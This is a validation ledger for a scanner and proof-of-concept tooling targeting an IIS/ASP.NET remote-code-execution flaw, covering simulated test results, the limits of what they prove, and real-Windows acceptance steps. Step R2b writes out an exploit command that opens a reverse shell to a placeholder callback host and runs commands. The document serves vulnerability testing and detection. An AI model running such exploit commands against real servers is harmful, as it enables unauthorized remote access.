# Validation ledger & checklist

> What is proven, what is assumed, and what you must run on real Windows to close the gap.
> Be precise about this when publishing or reporting — over-claiming validity is how
> tooling stops being trusted.

## Validated in CI-style conformance suite (`lab/validate.py`, 23/23 passing)

The suite runs our tooling against `lab/sim_iis.py`, which simulates the **documented
real-IIS response behaviors** (from Searchlight Cyber research, VulnCheck RCA, and the
upstream PoC lab matrix). Validated branches:

| # | Scenario | Asserted outcome |
|---|---|---|
| 1 | Discovery + fingerprint | IIS candidate detected from headers/body |
| 2 | Patch map (vulnerable build) | build read from error page, classified pre-Dec-2026 |
| 3 | Active check, body channel | marker + MachineName, HTTP 200, **chunked** response handled; evidence complete (verdict/request/response, SHA-256, UTC) |
| 4 | Active check, header channel | `X-NemesIIS` nonce match when body rewritten |
| 5 | Patched build | stops 2×400, sender classified "IIS bare Bad Request" |
| 6 | targetFramework site | full sweep, honestly inconclusive verdict |
| 7 | C# site | 500-after-delay → compile_note explaining VB payload death |
| 8 | WAF | stops 3×403 |
| 9 | Edge classifications | cloud-400 vs http.sys-400 correctly attributed |
| 10 | Build classification | 4.8.4813.0 / 4.8.9366.0 installed; 4.7.4100.0 pre-update |
| 11 | End-to-end CLI | exit 0, summary.md "VULNERABLE: 1", CSV row correct |
| 12 | Safe mode | no active traffic without `--authorized` |

Also verified separately: nuclei template payloads are **byte-identical** to the
upstream PoC's own request builder (asserted programmatically, 46/46).

## What this does NOT prove

1. That **real ASP.NET/IIS behaves as simulated**. The simulator implements the
   documented behaviors; the documentation comes from researchers who tested on real
   Windows. Confidence in that mapping is high (payload bytes are byte-identical to the
   upstream PoC, which upstream validated on real systems) — but it is inherited, not
   demonstrated by this repo.
2. That `Nemesiis.py`'s **detection logic never false-negatives** on unusual real-world
   response shapes (exotic chunking, multi-line headers, odd encodings).
## Inherited upstream evidence (Dec 2026-10, dinosn/CVE-2026-142748-htb-lab)

The payload's validity on real systems is inherited from two upstream lab campaigns:
upstream PoC (WS2022 pre/post-update, WS2019/2016 in-box) **and** the htb-lab repo
(WS2025 Standard Desktop + Datacenter Core: shell as app-pool identity, one request,
x86 and amd64 WinSxS names; WS2022 patched control → 400). See
`docs/nemesiis-cve-2026-142748.md` §9.

⚠ **Known detection blind spot:** the weaponized shell variant (same repo) writes no
marker and answers 500 — marker-based scanners (our nuclei template, phase 5) cannot see
it. Network URI rules (`detection/suricata.rules`) and EDR remain the detection layer
for that variant. Our scanner claims detection of the **marker variant + exposure
conditions** only.

## Real-Windows acceptance criteria (run before publishing a release claim)

Prereqs: Windows Server 2022 VM (RTM ISO ≈ in-box .NET 4.8.4805-era build = vulnerable),
stock IIS via `Enable-WindowsOptionalFeature` or Server Manager, no web.config
customization. Use `lab/setup-windows-lab.ps1` inside the guest to stage everything.

| Step | Command | Expected | Proves |
|---|---|---|---|
| R1 | `python3 pocs/Nemesiis.py -t <vm-ip> --authorized` (host→VM, or run in-guest vs localhost) | patch map: "before the December 2026 update"; active check exits with marker `NEMESIIS-RCE:<hostname>`; evidence files written | **core integration on real IIS/ASP.NET** |
| R2 | `python3 pocs/nemesiis_poc.py --target http://<vm-ip>` | exit 1, `result=VULNERABLE` | upstream payload fires as documented |
| R2b (depth, lab VMs only) | `./fetch-lab-poc.sh` then `poc-htb-rce.py --target http://<vm-ip> --callback <your-ip>:8000 --shell <your-ip>:4444 --run "hostname && whoami"` (fetches [dinosn/CVE-2026-142748-htb-lab](https://github.com/dinosn/CVE-2026-142748-htb-lab) from upstream, sha256-pinned; author-validated on WS2025 x64 + WS2022) | shell connects, `iis apppool\defaultapppool` printed, exit 0 | full-RCE depth proof (author-validated; lab machines only — not needed for standard bug-bounty reports) |
| R3 | Install the .NET Framework Dec-2026 cumulative → reboot → re-run R1 | 2×400 stop, patch map "is installed", no marker | patched-detection + no false positive |
| R4 | Add `<httpRuntime targetFramework="4.8"/>` to site, unpatch again-equivalent config → re-run | all-404, "not conclusive" verdict | correct labeling of hardened sites |
| R5 | `nuclei -t nuclei/CVE-2026-142748.yaml -u http://<vm-ip> -v` | critical finding with marker | templates valid under the real nuclei engine |
| R6 | `defender\Check-NemesIIS.ps1` (patched box) | all green, report file written | PS1 syntax + logic on real PowerShell |
| R7 | `python3 defender/scan-iis-logs.py --logs C:\inetpub\logs\LogFiles` after R1 | detects the R1 attempts | scanner works on real W3C field order |

Sign-off rule: R1–R5 must pass before any release notes claim "tested against real IIS".
